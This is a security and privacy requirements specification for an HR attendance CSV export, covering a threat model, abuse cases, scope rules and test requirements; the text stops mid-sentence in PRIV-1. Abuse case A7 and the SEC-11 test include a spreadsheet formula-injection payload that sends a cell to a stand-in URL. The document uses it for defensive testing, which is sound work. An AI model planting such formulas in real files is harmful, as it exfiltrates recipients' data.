---
slice: 101-attendance-report-export
artifact: 01c-security-privacy-requirements
author: hrms-security-privacy-engineer
date: 2026-12-08
status: recommendation for the spec gate — Surbhi decides
risk_tier: 1
---

# Slice 100 — Security and privacy requirements

**The slice in one line:** an HR Manager or System Manager presses one button on the
Attendance Record team view and gets a CSV of exactly the rows the filters on screen
select.

**Risk tier 1.** A file of staff attendance about up to a few hundred people leaves our
controls for ever. Who may make that file is a permission question.

**I recommend. I decide nothing.** Where a decision is Surbhi's or counsel's it is
marked, with what it blocks.

---

## What I read, and where

| Thing | Where | Label |
|---|---|---|
| The four slice documents | `00-decisions.md`, `00-idea.md`, `01-product-brief.md`, `01b-ux-design.md`, `01a-ux-opportunities.md` §1 and §10, `07-devops-inputs.md` §1 | read |
| `team_days` and the whole module | `alvoraa_portal/alvoraa_portal/attendance_correction.py` on **`origin/dev` at `213da2b1`** | read |
| The scope helpers | `hrms/hrms/alvoraa_hr_core/access.py` on `origin/dev` (`permitted_companies`, `permitted_branches`, `permitted_employee_filters`, `security_logger`, `log_refusal`) | read |
| The CSV export precedent | `performance_api.py` `export_cycle_kpis_csv` and `_csv_cell` | read |
| The durable-audit precedent | `joiner_invite.py` `export_submission`, `log_an_export`, `_write_joiner_row` | read |
| The audit DocType | `alvoraa_portal/.../doctype/alvoraa_photo_access_log/alvoraa_photo_access_log.json` | read |
| The row filter on that DocType | `register_notice.py` `_scope_sql`, `photo_log_query_conditions`; `hooks.py` entry | read |
| The scope test battery | `tests/test_team_scope_259.py` | read |
| The log-reaches-the-file test | `tests/test_security_log_alv391.py` | read |
| The endpoint-guard pattern | `tests/test_frame_endpoint_registry_034.py`, `tests/test_endpoint_guards_045.py` | read |
| The rate limiter | `field_app_limits.py` `_limited` | read |
| The portal's HTTP layer | `public/js/ess/portal.js` `acApi`, `gpFetch`, `gpSend`, `WRITE_CALL`, `CALL_LIMIT_MS` | read |
| Frappe's logger | `apps/frappe/frappe/utils/logger.py` in container `e2e603-bench` | **verified by running it** |
| `logs/security.log` size | container `e2e603-bench` | **verified by running it** |
| Attendance Request role permissions | `hrms/hrms/hr/doctype/attendance_request/attendance_request.json` on `origin/dev` | read |
| Our own baseline | `.claude/context/security-compliance-baseline.md`, `.claude/context/compliance-feature-map.md` | read |

**Branch note.** The shared checkout `/Users/mac/hr-app` sits at `9ab39cee`, **80 commits
behind `origin/dev`** (`git rev-list --left-right --count HEAD...origin/dev` → `0 80`).
Everything above was read out of `origin/dev` with `git show`, not out of the working
tree. I cite function names, never line numbers.

**I touched no implementation file, no dev site and no production.** The two container
reads were `ls` and `grep` inside `e2e603-bench`, another session's bench. Nothing was
written.

---

## Bad news first

1. **"Downloads are logged" is false today if we copy the nearest precedent.**
   `export_cycle_kpis_csv` writes one `security_logger()` line. That line *does* now
   reach a file — but the file is a `RotatingFileHandler` with
   `maxBytes=100_000, backupCount=20` (**proven**, `frappe/utils/logger.py`
   `create_handler`, read in `e2e603-bench`), so the whole history is about **2.1 MB and
   then the oldest lines are gone for good**. `security.log` in that container was
   already **80,889 bytes** — 81% of one rotation — after ordinary use. It is a tool for
   spotting misuse this week. It is **not** a record anyone can answer a question about
   in six months, and it does not meet CERT-In's 180-day log duty. **The export needs a
   durable row, on the pattern Surbhi already approved for joiner exports on 19 Nov
   2026.** See PRIV-1 and D7 below.

2. **The decided role list excludes the very person the brief promises the button to.**
   `HR User` holds `submit` on Attendance Request (**proven**, the DocType's own
   permissions), so `_may_review()` is true for them and they see the whole-team view
   today with full HR scope. `permitted_companies` treats `HR User` as a first-class HR
   scope holder (`HR_ROLES = {"HR Manager", "HR User"}`, **proven**). The ALV-259 test
   fixture's own "store HR person" is built with `roles=("HR User",)`. A list of
   *HR Manager and System Manager* therefore takes the button away from store HR, which
   `01-product-brief.md` §8 and `01b-ux-design.md` §1 both promise it to. **This is
   Surbhi's call, not mine** — see **Q1**, with my recommendation.

3. **The obvious scope test cannot fail.** `test_team_scope_259.py` creates **no
   Attendance rows at all** (**proven**: the string "Attendance" appears once in the
   file, in a docstring). Every assertion in it is about `out["people"]`, the picker
   list. `out["rows"]` is empty in all of them. If the export test reuses that fixture
   unchanged and asserts "the other store's person is not in the CSV", it passes on an
   **empty CSV** and proves nothing. See SEC-2's observability note — this is the single
   most important line in this document for the test engineer.

4. **The client gives up at 15 seconds, and "export" is not on the list of calls that
   wait.** `CALL_LIMIT_MS = 15000`, and `gpFetch` only waives it for a method whose last
   name segment starts with a verb in `WRITE_CALL` — `save|create|update|…`. **"export"
   is not in that list** (**proven**, read the regex). So a 25-second export shows the
   person "The file could not be made", while the server keeps running and the file never
   arrives. They will press it again. That is both a usability failure and the cheapest
   way to hold all 8 gunicorn threads. It belongs in the spec, with DevOps' timing run.

5. **The DPDP duties this feature engages are not in force yet.** ss.3-17 and Rules 3,
   5-16, 22, 23 commence about **13 May 2027** (baseline §2, phase dates re-checked
   23 Nov 2026). That does not make the feature safe to ship loosely: counsel's standing
   rule, the customer's own contract and the security questionnaire all bite today. It
   does mean nobody should be told "this is a DPDP requirement" as if it were already
   enforceable. ⚠ **COMPLIANCE — counsel.**

---

## 1. Threat model in four lines

**1 · Who would want this data, and what is the cheapest way to get it?**
Not an outsider. The cheapest route to a few hundred people's arrival and departure times
has always been *someone who is allowed in*: a curious HR colleague at one store wanting
to look at another store, a payroll clerk who keeps a personal copy "to be safe", or a
leaver who still has a working login on their last afternoon. The second-cheapest route
is the file itself after it is made — on a laptop, in a WhatsApp forward, on a shared
handset. The button does not create the motive; it lowers the effort from "copy rows by
hand" to one click, and the effort was the only control we had.

**2 · What is the blast radius of one mistake?**
One scope mistake = **every active employee on the tenant** for up to 92 days. On DTC's
numbers that is about 500 people and about 46,000 day-rows in one file (estimate, from
`07-devops-inputs.md` §1; DTC's real counts are **not checked** — no DTC data on any
bench I may touch). Cross-tenant is not reachable here: the endpoint is per-site, and
`team_days` reads only this site's tables. **One company inside a tenant is reachable**
if the scope is wrong: `permitted_employee_filters` is the only thing that keeps company A's
HR out of company B.

**3 · What does this make possible that was impossible before?**
Bulk removal of personal data from the system through the **portal**, by a person who has
no Desk access, with no technical skill. New field on a portal surface: **Employee ID**
(design §5, column 1). No new collection, no new automated decision, no new outbound
network flow, no model prompt.

**4 · How would we find out?**
Today: we would not. `team_days` writes nothing when it is called. If a store HR person
downloaded another store's month we would learn it from the customer. **That is the gap
this slice must close** — not because the export is uniquely dangerous, but because it is
the first surface where "who took what, when" is answerable at all. PRIV-1 is therefore
not paperwork; it is the detection.

---

## 2. Data inventory — what leaves the system

Every column in design §5 (15 columns after decision D-D), with its class, purpose,
retention once it is in the file, and who may see it.

| # | Field in the file | Sensitivity class | Purpose | Retention once downloaded | Who may see it |
|---|---|---|---|---|---|
| 1 | Employee ID | internal identifier | join to payroll | **outside our control for ever** | caller, by scope |
| 2 | Name | personal data | identify the person | outside our control | caller, by scope |
| 3 | Company | internal | tell two entities apart | outside our control | caller, by scope |
| 4 | Branch | personal data (location of work) | per-store lists | outside our control | caller, by scope; `No branch set` only for callers with no branch limit |
| 5 | Department | internal | grouping | outside our control | caller, by scope |
| 6 | Date | personal data in context | the day | outside our control | caller, by scope |
| 7 | Status | personal data (attendance fact) | the ask | outside our control | caller, by scope |
| 8 | Shift | internal | context | outside our control | caller, by scope |
| 9 | First in | **personal data, behavioural** | the ask | outside our control | caller, by scope |
| 10 | Last out | **personal data, behavioural** | the ask | outside our control | caller, by scope |
| 11 | Hours | personal data, behavioural | the ask | outside our control | caller, by scope |
| 12 | Punches | personal data, behavioural | explains a held day | outside our control | caller, by scope |
| 13 | Late in | **personal data, judgemental** | explains a day | outside our control | caller, by scope |
| 14 | Left early | **personal data, judgemental** | explains a day | outside our control | caller, by scope |
| 15 | Needs a look | personal data, judgemental | the ask | outside our control | caller, by scope |

**Columns 9-15 are the ones that matter.** Arrival and departure times, lateness and
"needs a look" are behavioural and judgemental facts about a named person. They are the
reason this is Tier 1 and not Tier 2. A reviewer will not ask about "Department".

**Deliberately absent, and this must stay true:** pay or any money, leave type or reason,
GPS or geofence result, photo, designation, any per-person total, rank or score.
(**Verified in code** that the row payload `team_days` returns already carries
`designation` — it is in the dict — so leaving it out of the file is a deliberate act the
test must pin, not a happy accident. See SEC-12.)

**Nothing new is collected or stored.** Every value above already exists on `Attendance`,
`Employee` or `Employee Checkin`. The file is a new *copy*, not a new *field*.

### The audit record's own inventory

| Field | Class | Why |
|---|---|---|
| who (login id) | personal data about an HR user | the only way to answer "who took it" |
| when | — | the clock |
| from / to date, branch, department, chip, person-filter *present or not* | internal | what the file held |
| row count | internal | what the file held |
| outcome (made / refused: too long / refused: no permission / refused: too many) | internal | misuse pattern |

**No employee names, no employee ids, no column values.** The record says *a file of 412
rows for Riverside Store was taken*, never *whose rows*. (A named-person filter is
recorded as "one person was named", not as which — PRIV-2.)

---

## 3. Access intent — including who must NOT see what

The analyst builds the permission matrix from this table.

| Caller | Sees the button? | Gets a file? | What the file may contain |
|---|---|---|---|
| **System Manager / Administrator** | yes | yes | every active employee on the site, every company, including people with no branch, labelled `No branch set` |
| **HR Manager with Company User Permissions** | yes | yes | **only those companies**. Never another company's people |
| **HR Manager with a Branch User Permission (store HR)** | yes | yes | **only those branches, inside those companies**. **Never a person whose branch is empty** |
| **HR Manager with no company and no branch entitlement** (the tenant-admin login shape) | yes | yes | every active employee. This is deliberate and pre-existing — see the note below |
| **HR User** (incl. store HR as the test fixture builds them) | **open — Q1** | **open — Q1** | if given it: exactly their entitlement, same rules as HR Manager |
| **A tenant's own role holding `submit` on Attendance Request but no HR role** (DTC's Payroll team, HR Data Officer, if ever granted it) | **no** | **no** | — |
| **Line manager** | no | **no, and the endpoint refuses** | — |
| **Plain employee** | no | no, and the endpoint refuses | — |
| **Guest / not signed in** | no | no, and the endpoint refuses | — |
| **A caller whose own Employee record has gone `Left` while the login still works** | no | **must be fenced, not widened** | — |

**The fourth row looks like a hole and is a deliberate decision.** `team_days` narrows by
`permitted_employee_filters()` **only when `permitted_companies()` is non-empty**; a
caller with no companies and no Branch permission falls through to
`scope = {"status": "Active"}` — every active employee. The comment in `team_days` gives
the reason: a tenant's central HR login is HR Manager with no Employee record and no
Company permission, and narrowing them unconditionally showed them **nobody** (403 people
became 0 on the PPJ data). `test_team_scope_259.py`
`test_central_hr_with_no_company_entitlement_still_sees_everybody` pins it. The export
inherits it. **I am not reopening it**; I am stating it so nobody writes "HR only ever
sees their own companies" on a questionnaire.

**The ninth row is the leaver trap** (lesson 3). `permitted_companies` falls back to the
caller's own **Active** Employee record. When a store HR person is marked `Left` and the
login is not yet disabled, their companies go empty — and a company-keyed guard would
then hand them the whole site. `team_days` already closes this by asking
`permitted_branches()` separately in the `else` arm. **The export must call the same code
and not re-derive the scope**, or the hole comes back. That is SEC-1, and it is the
requirement most likely to be quietly broken.

---

## 4. Obligations engaged

| Obligation | Source, and when I last checked it | What it requires here |
|---|---|---|
| **DPDP Act 2023 s.8(4)-(5) reasonable safeguards; purpose limitation; storage limitation** | Baseline §2, *verified 24 Aug 2026*, phase dates re-checked **23 Nov 2026**. **The 24 Aug read is 106 days old — stale by our own 90-day rule.** ss.3-17 commence about **13 May 2027** | Scope enforcement, a record of each export, no data beyond the purpose. Not yet enforceable; design to it anyway |
| **CERT-In Directions, 28 April 2022 §3 — ICT logs kept for a rolling 180 days, in Indian jurisdiction** | Baseline §3, *verified 24 Aug 2026* — **106 days old, stale; re-verify before quoting it to a customer** | A 2.1 MB rotating file is not 180 days of anything. A DocType row is. Residency is already an open gap (baseline §3a: everything runs in France) and this slice does not change it |
| **Counsel's standing rule: every export of personal data is logged** | Memory `legal-joiner-form-rules-2026-10` (Oct 2026) and `counsel-answers-nov24` (24 Nov 2026) | PRIV-1 |
| **Surbhi's decision, 19 Nov 2026: "no export through the product without a record"** | `joiner_invite.py` `log_an_export` docstring, and the audit-row-first design it describes | PRIV-1, in that exact shape: row first, refuse if it cannot be written |
| **Surbhi's decision, 19 Nov 2026: joiner export audit rows are kept indefinitely**, taken knowing counsel's 18 Sep 2026 position against indefinite retention of personal data | `_write_joiner_row` docstring | PRIV-5 asks whether the same answer applies to this row type |
| Code on Wages / payroll law | Baseline, verified 4 Dec 2026 | **Not engaged.** No money in the file |
| EU AI Act | Baseline §6 | **Not engaged.** No model, no prompt, no inference |
| GDPR | Baseline §1 | Not engaged by our customers today. The controls above are the stricter ones anyway |

**I am not a lawyer.** Everything marked ⚠ COMPLIANCE needs counsel, and I have written
each as a question with the decision it blocks.

---

## 5. Abuse cases

Each one is written as *this actor, in this state, calling this path, sees this data*.

| # | The abuse | Who | Path | What they get today without the requirement | Stopped by |
|---|---|---|---|---|---|
| A1 | **The curious colleague.** Riverside Store's HR person wants Hillview's November. | HR User or HR Manager with a Branch permission on Riverside only | the export endpoint, with `branch="Hillview"` or with no branch at all | If the endpoint re-implements the scope: every active employee on the tenant, with arrival and departure times. This is **exactly ALV-259**, which shipped once already on `team_days` and was found only after a store HR person saw 403 people instead of 72 | SEC-1, SEC-2 |
| A2 | **Head office through the side door.** The same person asks for the people with no branch. | as A1 | the export endpoint | Frappe's User Permissions are not strict, so an **empty** branch passes a Branch permission. Head office's attendance in a store manager's spreadsheet (DEF-6, 16 Sep 2026) | SEC-3 |
| A3 | **Naming one person.** The same person passes `employee=<another store's person>`. | as A1 | the export endpoint's person filter | `team_days` refuses this via `_subject`. A new endpoint that builds its own query does not | SEC-1, SEC-4 |
| A4 | **The departing employee.** Marked `Left` on Friday, login still live, downloads the whole company on their way out. | ex-store-HR | the export endpoint | `permitted_companies` returns empty for them, so a company-only guard hands them **the whole site** — they gain access by leaving | SEC-1, SEC-2 (the `permitted_branches` arm) |
| A5 | **The over-scoped manager.** A line manager with 18 reports wants a file of their team. | line manager | the export endpoint, called by hand with curl or the console | The brief deliberately gives managers no button. A button-only control gives them the file anyway | SEC-5 |
| A6 | **The guest.** Anyone, not signed in. | Guest | `/api/method/...export...` | `@frappe.whitelist()` without `allow_guest` already refuses a Guest, but a new endpoint is one keyword away from not doing so, and nothing in `attendance_correction.py` is covered by the discovered guard test (see SEC-5) | SEC-5 |
| A7 | **The spreadsheet that runs code.** A branch, department, shift or employee name typed by HR as `=HYPERLINK("http://x?d="&A1,"ok")`. | anyone who can edit an Employee, Branch or Shift Type record | the file, opened in Excel by a third party | Excel runs it and can exfiltrate the row to a URL. This is a **DDE/formula injection against the recipient's machine**, not against us, which is why it gets missed | SEC-11 |
| A8 | **Hold the box.** Ten exports in ten seconds. | any entitled caller, or a stuck retry loop caused by the 15-second client timeout (Bad news 4) | the export endpoint | nginx limits 120 requests a minute **per IP**, counting requests not weight. Five heavy exports hold 5 of the 8 gunicorn threads, with no container memory limit behind them | SEC-9, SEC-10 |
| A9 | **The permanent copy.** HR downloads, saves to `.xlsx`, forwards on WhatsApp; or an HR person on a **shared frontline handset** downloads to the device's Downloads folder. | any entitled caller | the file, after it exists | Nothing. **This cannot be prevented and Surbhi has accepted it** (decision D-A, 8 Dec 2026). See §8 | PRIV-1, PRIV-3, PRIV-6 — detection and honesty, not prevention |
| A10 | **The URL that remembers.** A GET export leaves the filters, and a named person, in browser history, in nginx access logs and in any `Referer`. | the caller, and anyone later on that machine | a GET request | A shareable, bookmarkable, logged URL that reproduces personal data | SEC-6 |
| A11 | **The quiet disk copy.** Someone builds "generate, attach a File, give a link" instead. | whoever implements it | `/files/<name>.csv` | A `File` created from code is **public unless `is_private=1`**, and nginx serves `/files/` through to Frappe. A fetchable attendance file with no login, never cleaned up, possibly in backups (DevOps OPS-5, P1) | SEC-7 |

---

## 6. Security requirements — `SEC-1` to `SEC-12`

Every one says what must be true and how it will be tested. The analyst must trace each
to an acceptance criterion; the test engineer must prove each.

---

### SEC-1 · One row-builder, not two

**What must be true.** The rows in the file come from the **same call to the same server
function** that builds the screen's rows — `attendance_correction.team_days` — with the
caller's filters. The export endpoint must not contain its own `frappe.get_all("Employee", …)`,
its own `frappe.get_all("Attendance", …)`, or its own copy of the scope logic. It asks
`team_days` for the whole set (`page_length`/`limit` raised to cover the set) and writes
what comes back.

**Why.** This is the screen's own rule, verbatim above `trState` in `portal.js`: *THE
SERVER DECIDES WHO MAY BE SEEN AND ACTED ON… This screen never works the reporting line
out for itself.* Every one of A1-A4 is prevented by this one requirement and by nothing
else. ALV-259 happened precisely because one reader built its own query (and lesson 2:
when you find one scoped reader, grep for its unscoped siblings — I did; there are none
in `attendance_correction.py` today, and this slice must not add the first).

**How it will be tested.**
1. A structural test that reads the export module's source with `ast` and fails if it
   contains a `frappe.get_all` / `frappe.db.sql` / `frappe.qb` against `Employee`,
   `Attendance` or `Employee Checkin`. This is the only test that keeps working when
   somebody "optimises" the endpoint in six months.
2. A behavioural test that calls the export and `team_days` as the **same login with the
   same filters** and asserts the set of `(employee, date)` pairs is **equal**, for at
   least: no filter; a branch; a department; a named person; a chip (`only`); and a set of
   over 2,000 rows (so the `limit=2000` safety net is proven not to clip the file).
3. **Break-test:** replace the `team_days` call with a direct `get_all` over all active
   employees and watch tests 1 and 2 both go red. Restore. Record that you did it.

---

### SEC-2 · The file is never wider than the caller's entitlement

**What must be true.** For every caller, the set of employees appearing in the file is a
**subset of `permitted_employees()`** for that caller, and a subset of what `team_days`
returns to them. No role is exempt except Administrator and System Manager, for whom the
entitlement is "everybody" by design.

**How it will be tested.** Extend `test_team_scope_259.py`'s `TeamScopeCase`, which already
builds the four kinds of caller, two stores, a no-branch person and a store HR person with
a Branch User Permission. Add an `exported_to(user, **filters)` helper beside the existing
`shown_to`, returning the set of employee ids **parsed out of the CSV text**, and assert:

- store HR: own-branch person **in**, other store's person **not in**;
- central HR (HR Manager, no Employee record, no Company permission): all three **in**;
- Administrator: all three in;
- line manager: refused (SEC-5);
- store HR whose own Employee record is set inactive: **still fenced** — mirror
  `test_a_store_hr_person_whose_employee_record_goes_inactive_is_still_fenced`;
- and the invariant `exported <= permitted_employees()` for every caller, mirroring
  `test_the_entitlement_and_the_page_agree`.

**What must exist for this control to be observable — read this twice.**
`test_team_scope_259.py` **creates no Attendance rows** (proven: the word "Attendance"
appears once in that file, in a docstring). Its assertions are all about `out["people"]`.
A CSV test built on that fixture unchanged would assert "the other store's person is not
in the file" against an **empty file** and pass for ever. So the fixture **must be extended
to insert submitted `Attendance` rows (`docstatus = 1`) inside the date range for all
three people** — the one in my store, the one in the other store, and the one with no
branch — and each test must first assert that the caller's own file is **non-empty**
before asserting what is absent from it. A test that cannot distinguish "correctly fenced"
from "nothing there" is the shape that cost us slice 028 (0 of 806 appraisals), and it is
the same shape here.

---

### SEC-3 · An employee with no branch is outside a branch-limited caller's file

**What must be true.** A caller limited by `permitted_branches()` never receives a row for
an employee whose `branch` is empty. This is not a tidy-up: Frappe's User Permissions are
**not strict**, so an empty value passes a Branch permission in an ordinary Desk list
(`permitted_branches` says so in its own docstring; DEF-6, 16 Sep 2026).

**How it will be tested.** The `no_branch` employee in the extended fixture above, with
submitted Attendance rows in range, must be absent from store HR's CSV and present in
central HR's and the System Manager's, where it is labelled `No branch set`.
**Break-test:** drop the `branch` key from the scope dict and watch exactly this test fail.

---

### SEC-4 · A named person cannot be used to step outside the scope

**What must be true.** An export with a `employee=<id>` filter for somebody outside the
caller's entitlement raises `frappe.PermissionError` and produces no file — the same
refusal `team_days` gives today through `_subject`.

**How it will be tested.** Mirror
`test_nor_reach_them_through_the_team_page_one_person_filter` against the export endpoint:
store HR, `employee=self.in_theirs`, `assertRaises(frappe.PermissionError)`. Also assert
**no audit row was written for a refused-by-scope call other than the refusal row**
(PRIV-1), and that the response carries no partial CSV.

---

### SEC-5 · The role gate is on the server, and the endpoint ships its three guard tests

**What must be true.**

1. The endpoint itself checks the caller's role list — the decided list is **HR Manager
   and System Manager** (`00-decisions.md` #3), pending **Q1** — **and** the scope check
   of SEC-1/SEC-2 runs underneath it. Removing the button from the page is not the
   control; the server refusing is.
2. A **Guest** is refused. (`@frappe.whitelist()` without `allow_guest=True` already does
   this; the requirement exists so the keyword cannot be added later without a red test.)
3. A **line manager** and a **plain employee** are refused, with the same words as any
   other refusal — refusals must not differ by cause (the rule
   `test_endpoint_guards_045.py` enforces for Wave 4 modules).
4. The refusal is a `PermissionError` and goes through the existing `refuse()` /
   `log_refusal` hub in `hrms.alvoraa_hr_core.access`, so it lands in `security.log`.

**Why this needs saying.** **`attendance_correction.py` is covered by no automatic guard
discovery.** `test_frame_endpoint_registry_034.py`'s `MODULES` is
`frame_api, inbox_api, staff_api, home_api, pay_api, time_api`, and
`test_endpoint_guards_045.py`'s `WAVE4_MODULES` is `team_api, growth_api` (**both proven**
by reading the files). Neither includes this module, so nothing fails if the new endpoint
ships with no guard test at all. A gate that does not run is not a gate.

**How it will be tested.** Three tests in the same commit as the endpoint — Guest,
wrong-persona, scope — per the house rule stated in `test_frame_endpoint_registry_034.py`'s
own docstring. **Recommended, cheapest option, Surbhi's call:** add
`attendance_correction` to `test_endpoint_guards_045.py`'s discovered module tuple — one
line, and every future endpoint in the module is covered automatically. **Caveat before
anyone does it:** it would also apply the Guest / wrong-persona / scope checks to the
**10 existing whitelisted functions** in the module, and I have not run it, so it may go
red on pre-existing gaps. That is useful information, not a reason to skip it, but it is
not this slice's job to fix what it finds. **Decision: Surbhi** (see Q4).

---

### SEC-6 · POST only; no filter and no person ever appears in a URL

**What must be true.** The export endpoint is `@frappe.whitelist(methods=["POST"])`. A GET
to it is refused. The file content is returned in the response body, not fetched from a
URL that reproduces it.

**Why.** Three reasons, in order. (a) A GET URL carrying `from`, `to`, `branch` and
possibly `employee=<id>` lands in browser history, in nginx's access log and in any
`Referer` header — a reproducible personal-data query, kept somewhere nobody is managing
(A10). (b) `team_days` itself is plain `@frappe.whitelist()` today, so GET is allowed on
it; the new endpoint must not inherit that. (c) The existing rate limiter only works on
POST: `_limited` wraps Frappe's `rate_limit(..., methods=["POST"])` (**proven**,
`field_app_limits.py`), so a GET export cannot be rate-limited at all.

**The client already cooperates — this is free.** `acApi` calls `gpFetch(method, args || {})`,
and `gpSend` sends `method: args !== undefined ? "POST" : "GET"`. Because `acApi` always
passes an object, **every portal call from this panel already goes out as POST**
(**proven** by reading `acApi`, `gpFetch` and `gpSend`). This answers DevOps' open item
"whether `acApi` calls are POST" — they are. ALV-411 set the same rule next door:
`raise_for_report` is `methods=["POST"]` with the comment *"a write; no GET link may change
attendance"*. The same logic applies to a read that produces a file.

**How it will be tested.** An HTTP-level test (not a direct Python call) that a GET to the
endpoint is refused and a POST succeeds — the same shape as the existing over-HTTP tests
in this app. A direct Python call cannot prove a method restriction.

---

### SEC-7 · Nothing is written to disk, and no new copy of the data is kept

**What must be true.** Producing the file creates **no `File` record**, writes nothing
under `sites/<site>/public/files` or `private/files`, creates no new DocType row holding
attendance values, no cache entry holding rows, and no temporary file. The CSV exists in
memory and in the response, and nowhere else.

**Why.** A1-A11's worst case: a `File` created from code is **public unless `is_private=1`**,
nginx passes `/files/` through to Frappe, nothing cleans it up, and it may be in backups
(DevOps OPS-5, rated P1; the last two points marked not-checked by DevOps and still not
checked by me). This is also the **opposite failure** I am required to look for at review:
the slice must not quietly grow a cache, a copy, a new export surface or a new public route
it did not need.

**How it will be tested.** Count `File` rows before and after a successful export and assert
equality. Assert the response carries the bytes. A structural test that the export module
contains no `is_private`, no `save_file`, no `attach`, no `open(` and no `tempfile`.
**Caution for the test engineer:** do **not** count a `User`'s Files as an oracle — saving a
`User` inserts a `File` of its own (memory note). Count `File` rows filtered to
`attached_to_doctype` in (`Attendance`, `Employee`) plus unattached rows created in the
window, or diff by `name`.

---

### SEC-8 · No `ignore_permissions` on any read path

**What must be true.** The export adds **zero** `ignore_permissions=True` to any read.
`attendance_correction.py` on `origin/dev` contains **four mentions of
`ignore_permissions` and all four are comments saying there is none** (**proven**: module
docstring "NO ignore_permissions ANYWHERE IN THIS MODULE, deliberately", plus three
`# No ignore_permissions…` comments). That property must survive this slice.

**The one permitted exception, named here so it is not a loophole:** the audit row insert
in PRIV-1 uses `insert(ignore_permissions=True)`, exactly as `_write_joiner_row` does,
because the audit DocType grants `create` to **no role** — that is what makes the rows
un-forgeable by a user. Nothing else.

**How it will be tested.** `grep -c "ignore_permissions" ` on the changed files, asserted in
a test, with the audit-row line allow-listed by line content rather than by count. The
repo-wide counter (the gate that can only go down) is a separate piece of work and is
**not** this slice's job.

---

### SEC-9 · One export at a time, per person, rate-limited

**What must be true.** The endpoint is wrapped in the existing
`_limited(SELF_KEY, "user", limit=N, window=S)` from `field_app_limits.py`. **N and S are
not yet numbers** — they wait on DevOps' timing run (OPS-8) and are Surbhi's call
(D-C, OPS-3). The refusal says how long to wait, which `_limited` already provides via
`retry_after_s`.

**Why.** nginx's `/api/` limit is 120 requests a minute **per IP**, counting requests, not
weight (DevOps §6, proven from `nginx.conf`). Five heavy exports hold 5 of the 8 gunicorn
threads, and **no container in either compose file sets a memory limit** (DevOps §3,
proven by grep). Disabling the button while the call runs stops an honest double-click; it
is not protection.

**The number must account for the real job and for the retry storm.** Seven stores at month
end is seven downloads in a row (brief §13). And because the client gives up at 15 seconds
while the server carries on (Bad news 4), a slow export **manufactures retries**. A limit of
5 in 10 minutes would lock out the real job; DevOps suggests 10 in 10 minutes. **Not my
decision.**

**How it will be tested.** `_limited` writes `wrapper.__alvoraa_limit__ = (field, source,
limit, window)` precisely so a test can read the limit off the function and pin the whole
table (**proven**, read the helper). So: one test asserting the tuple is exactly what was
decided, and one behavioural test that call N+1 within the window is refused with a wait
time and **produces no file and no audit row for a file that was not made**.

---

### SEC-10 · The date cap is enforced on the server, in words

**What must be true.** The export refuses a period longer than the cap, server-side, with
the same sentence the screen shows, and produces no partial file. **The cap number is open
(D-B, OPS-2)** and is Surbhi's after the timing run.

**What is already true, and worth knowing before anyone builds a refusal state.**
`team_days` already throws *"Please choose a period of three months or less."* for
`(to_date - from_date).days > 92` (**verified in code**). So **if the cap is 92, the screen
cannot reach a period the file would refuse**, and design §4.3's refusal state is
unreachable — the UX designer flagged this and built it only in case the cap comes in lower.
If Surbhi sets the cap at 92, delete that state rather than ship a screen nobody can reach.

**How it will be tested.** Call the export directly with a period one day over the cap and
assert the throw, the exact words, and that no CSV is returned. Call it at exactly the cap
and assert it succeeds. **Break-test:** raise the cap by one day in the code and watch the
over-cap test fail.

---

### SEC-11 · Every text cell is written so a spreadsheet will not run it

**What must be true.** Every value written into the file passes through `_csv_cell`
(`performance_api.py`) or an identical guard: a string beginning `=`, `+`, `-`, `@`, tab or
carriage return is prefixed with an apostrophe.

**Which columns actually carry the risk.** Name, Branch, Department, Shift, Company and
Employee ID are all **tenant-entered text**. Any of them can begin with `=`. Date, Status,
Hours, Punches, First in, Last out, Late in, Left early and Needs a look are generated by
us. All 15 go through the guard anyway, because "this column is safe" is the sentence that
ages badly.

**How it will be tested.** A unit test over the guard with each of `=`, `+`, `-`, `@`, `\t`,
`\r` **and** a real end-to-end test: create an Employee whose name is
`=HYPERLINK("http://x","ok")` and a Branch named `=1+1`, export, and assert both cells in
the CSV text begin with an apostrophe. A guard tested only in isolation does not prove the
writer uses it. **Break-test:** remove the `_csv_cell` wrapper from the writer row and watch
the end-to-end test fail, not just the unit test.

**One thing I checked and am not asking for.** `_csv_cell` does not guard a cell beginning
with a **space** followed by `=`. Excel does not treat `" =1+1"` as a formula, so I am not
asking for a change. **Label: inferred** from how Excel parses a leading space; I did not
test it in Excel. If anyone does ask for it, it is a one-character change to the existing
helper and should be made there, once, not here.

---

### SEC-12 · Exactly the 15 agreed columns, and nothing else, ever

**What must be true.** The header row is exactly, in order: Employee ID, Name, Company,
Branch, Department, Date, Status, Shift, First in, Last out, Hours, Punches, Late in, Left
early, Needs a look. The file contains **no** pay or money field, no leave type or reason,
no GPS or geofence result, no photo or file reference, **no designation**, and no
per-person total, rank or score.

**Why "no designation" needs its own clause.** `team_days` already returns `designation` in
every row dict (**verified in code**). It is one keystroke from the file. The brief and the
design both exclude it. Only a test keeps it excluded.

**Why a negative test and not just a positive one.** The real risk is not this slice; it is
the next person who adds a column to `team_days` for a different reason and finds it in the
export for free. This is the one place in the slice where I would reach for the shape I
always prefer — make the safe thing the default. The cheapest version of that here, and the
only one I will ask for, is a test keyed on an **allow-list**: the file's header set must
equal the 15 agreed names, and the writer must name each column explicitly rather than
iterating over the row dict.

**How it will be tested.**
1. Header equality against the literal 15-name list, in order.
2. A structural test that the writer does not iterate over the row dict's keys
   (`for k in row`, `row.values()`, `dict(**row)`), so a new field in `team_days` cannot
   leak into the file.
3. A negative content test: export rows for a person who has a salary structure, an
   approved leave with a reason, a check-in with a geofence result and a check-in photo, and
   assert none of those values appears anywhere in the CSV text.
4. **Break-test:** append `designation` to the writer and watch tests 1 and 2 fail.

---

## 7. Privacy requirements — `PRIV-1` to `PRIV-6`

---

### PRIV-1 · A durable row, written **before** the file, and the export refuses if it cannot be written

**This is item D7, and this is my answer.**

**What must be true.** Each export writes **one durable row in a DocType**, and the row is
written **first**. If the row cannot be written, the export refuses and **no file is
produced**. Not a log line. Not a line plus a row. One row.

**The row must say:** who (the login), when, the period, each filter in words, whether a
person was named (not which), the row count, the company or branch scope that applied, and
the outcome (`made`, `refused: too long`, `refused: no permission`, `refused: too many`).

**Why a row and not `security_logger()`.** Four reasons, in descending order of weight.

1. **The file rotates away.** `create_handler` in the installed Frappe uses
   `RotatingFileHandler(maxBytes=100_000, backupCount=20)` — **proven**, read in container
   `e2e603-bench`. That is about **2.1 MB of total history**, then the oldest lines are
   overwritten for good. `logs/security.log` in that container was already **80,889 bytes**
   — **verified by running it**, `ls -la`, 8 Dec 2026 07:40. Four-fifths of one rotation, on
   a bench. A live tenant will roll through the whole 2.1 MB in a time nobody has measured,
